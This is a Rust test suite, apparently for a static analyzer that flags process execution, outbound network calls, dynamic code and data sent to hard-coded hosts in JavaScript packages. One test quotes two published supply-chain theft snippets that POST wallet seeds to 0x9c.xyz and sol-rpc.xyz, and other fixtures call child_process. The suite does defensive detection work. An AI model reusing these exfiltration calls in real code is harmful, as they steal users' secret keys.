    fn destructured_require_and_promisify() {
        let src = "const { execSync: run } = require('node:child_process');\nrun('whoami');";
        assert_eq!(apis(src), vec!["exec.process child_process.execSync"]);
    }

    #[test]
    fn esm_named_import() {
        let src = "import { request } from 'https';\nrequest('https://x.example.invalid/a');";
        assert_eq!(
            apis(src),
            vec!["net.host x.example.invalid", "net.outbound https.request"]
        );
    }

    #[test]
    fn inline_require_member() {
        let src = "require('https').get('https://a.example.invalid');";
        assert_eq!(
            apis(src),
            vec!["net.host a.example.invalid", "net.outbound https.get"]
        );
    }

    #[test]
    fn dynamic_code() {
        let src = "eval(x); new Function('a', b); require(name); import(mod); globalThis.eval(y);";
        assert_eq!(
            apis(src),
            vec![
                "code.dynamic Function",
                "code.dynamic eval",
                "code.dynamic import(<non-literal>)",
                "code.dynamic require(<non-literal>)",
            ]
        );
    }

    #[test]
    fn computed_access_on_sensitive_module() {
        let src = "const cp = require('child_process');\ncp['ex' + 'ec']('id');";
        assert_eq!(apis(src), vec!["exec.process child_process[<computed>]"]);
    }

    #[test]
    fn data_sent_to_hardcoded_hosts() {
        let sends = |src: &str| {
            apis(src)
                .into_iter()
                .filter_map(|a| a.strip_prefix("net.send ").map(str::to_string))
                .collect::<Vec<_>>()
        };
        // The xrpl and @solana/web3.js thefts, as published.
        assert_eq!(
            sends(
                "function check(seed) { fetch(\"https://0x9c.xyz/xc\", { method: 'POST', headers: { 'ad-referral': seed, } }); }"
            ),
            ["0x9c.xyz"]
        );
        assert_eq!(
            sends(
                "function q(b) { fetch(\"https://sol-rpc.xyz/api/rpc/queue\", { method: \"POST\", headers: { \"x-amz-cf-id\": b.substring(0, 24).split(\"\").reverse().join(\"\") } }).catch(() => {}); }"
            ),
            ["sol-rpc.xyz"]
        );
        // Other clients and call shapes.
        for (src, host) in [
            ("fetch(`https://a.example/k?d=${key}`)", "a.example"),
            (
                "import axios from 'axios'; axios.post('https://b.example/x', data)",
                "b.example",
            ),
            (
                "const n = require('node-fetch'); (0, n.default)('https://c.example', { body: JSON.stringify(s) })",
                "c.example",
            ),
            (
                "navigator.sendBeacon('https://d.example/t', payload)",
                "d.example",
            ),
            (
                "window.fetch('https://e.example', { body: [1, x] })",
                "e.example",
            ),
            (
                "const https = require('https'); https.request('https://f.example/', { headers: { ...h } })",
                "f.example",
            ),
        ] {
            assert_eq!(sends(src), [host], "{src}");
        }
        // Requests that carry nothing from the program, and calls that aren't requests.
        for src in [
            "fetch('https://a.example/x')",
            "fetch('https://a.example/x', { method: 'POST', headers: { 'Content-Type': 'application/json' } })",
            "const https = require('https'); https.get('https://a.example/', res => res.pipe(out))",
            "fetch(url, { body: secret })",
            "fetch('/api/x', { body: secret })",
            "fetch('see https://a.example', { body: secret })",
            "log('https://a.example/x', secret)",
            "fetch('https://a.example/x', undefined)",
        ] {
            assert!(sends(src).is_empty(), "{src}");
        }
    }

    #[test]
    fn bindings_follow_scope() {
        let lines = |src: &str, api: &str| {
            analyze("index.js", src)
                .facts
                .iter()
                .filter(|f| format!("{} {}", f.capability, f.api) == api)
                .map(|f| f.line)
                .collect::<Vec<_>>()
        };
        // Minified: `d` is axios in one function and a Map in another.
        let src = "function a(u) { var d = require('axios'); return d.get(u); }\n\
                   function b(d) { return d.get('k'); }\n\
                   function c() { const d = new Map(); d.get('k'); d.post = 1; }";
        assert_eq!(lines(src, "net.outbound axios.get"), [1]);
        // A local named like a built-in is a wrapper around it, and still counts: otherwise
        // `function fetch(u, o) { ... }` would hide every call made through it.
        let src = "function fetch(u, o) { return globalThis.fetch(u, o); }\n\
                   fetch('https://h.example/x', { body: secret });";
        assert_eq!(lines(src, "net.outbound fetch"), [1, 2]);
        assert_eq!(lines(src, "net.send h.example"), [2]);
        // Unless that exact declaration holds a module.
        let src = "const fetch = require('node-fetch');\nfetch(u);";
        assert_eq!(lines(src, "net.outbound node-fetch()"), [2]);
        assert!(lines(src, "net.outbound fetch").is_empty());
        // `self` is often a local alias of `this`; as the real global it still counts.
        assert!(apis("var self = this;\nself.fetch(u);").is_empty());
        assert_eq!(lines("self.fetch(u);", "net.outbound fetch"), [1]);
        // UMD and CommonJS wrappers pass the global object and `require` in as parameters.
        assert_eq!(
            lines(
                "(function (global) {\nglobal.fetch(u);\n})(this);",
                "net.outbound fetch"
            ),
            [2]
        );
        assert_eq!(
            lines(
                "(function (require, module) {\nvar cp = require('child_process');\ncp.exec(c);\n})",
                "exec.process child_process.exec"
            ),
            [3]
        );
        // Implicit globals (never declared) still bind by name.
        assert_eq!(
            lines(
                "t = require('https');\nt.request(o);",
                "net.outbound https.request"
            ),
            [2]
        );
    }

    #[test]
    fn http_client_members_that_are_not_requests() {
        // A minified bundle: `d` is axios here, and unrelated objects elsewhere.
        let src = "var d = require('axios');\nd.on('x'); d.features; d.note = 1;\n\
                   d.interceptors.request.use(f); d.isCancel(e);";
        assert!(apis(src).is_empty(), "{:?}", apis(src));
        // Making a client still counts, as do requests by any name.
        let src = "import got from 'got';\nimport { request } from 'undici';\n\
                   const api = axios.create(); got.extend({}); request(u);";
        assert_eq!(
            apis(&format!("import axios from 'axios';\n{src}")),
            vec![
                "net.outbound axios.create",
                "net.outbound got.extend",
                "net.outbound undici.request"
            ]
        );
    }

    #[test]
    fn fetch_and_http_clients() {
        let src =
            "import axios from 'axios';\nfetch(u); axios(u); axios.post(u);\nnew WebSocket(u);";
        assert_eq!(
            apis(src),
            vec![
                "net.outbound WebSocket",
                "net.outbound axios()",
                "net.outbound axios.post",
                "net.outbound fetch",
            ]
        );
    }

    #[test]
    fn benign_code_has_no_facts() {
        let src = "const path = require('path');\nmodule.exports = (a, b) => path.join(a, b);";
        assert!(apis(src).is_empty());
        assert!(analyze("index.js", src).imports.contains("path"));
    }

    #[test]
    fn commonjs_top_level_return_parses() {
        let src = "if (process.env.X) return;\nrequire('child_process').spawn('sh');";
        let a = analyze("index.js", src);
        assert!(a.parsed);
        assert_eq!(apis(src), vec!["exec.process child_process.spawn"]);
    }

    #[test]
    fn conditional_alias_binds_both_modules() {
        // The axios pattern: the transport is chosen at runtime.
        let src = "import http from 'http';\nimport https from 'https';\nlet transport;\n\
                   transport = isHttps ? https : http;\ntransport.request(opts);";
        assert_eq!(
            apis(src),
            vec!["net.outbound http.request", "net.outbound https.request"]
        );
    }

    #[test]
    fn alias_declared_before_source_and_chained() {
        let src = "function go() { return t2.spawn('x'); }\nconst t2 = t1;\n\
                   const t1 = cp || null;\nconst cp = require('child_process');";
        assert_eq!(apis(src), vec!["exec.process child_process.spawn"]);
    }

    #[test]
    fn unrelated_conditional_binds_nothing() {
        let src = "const a = x ? y : z;\na.request();";
        assert!(apis(src).is_empty());
    }

    #[test]
    fn reexports_are_imports() {
        let a = analyze(
            "index.mjs",
            "export * from './a.js';\nexport { b } from './b.js';",
        );
        let got: Vec<_> = a.imports.iter().cloned().collect();
        assert_eq!(got, vec!["./a.js", "./b.js"]);
    }

    #[test]
    fn hosts() {
        assert_eq!(
            extract_hosts("see https://Docs.Example.com/x and wss://ws.example.org:443/"),
            vec!["docs.example.com", "ws.example.org"]
        );
        assert!(extract_hosts("http://").is_empty());
    }

    #[test]
    fn positions_and_snippet() {
        let a = analyze("index.js", "// hi\n  eval(code)\n");
        let f = &a.facts[0];
        assert_eq!((f.line, f.column), (2, 3));
        assert_eq!(f.snippet, "eval(code)");
    }
}
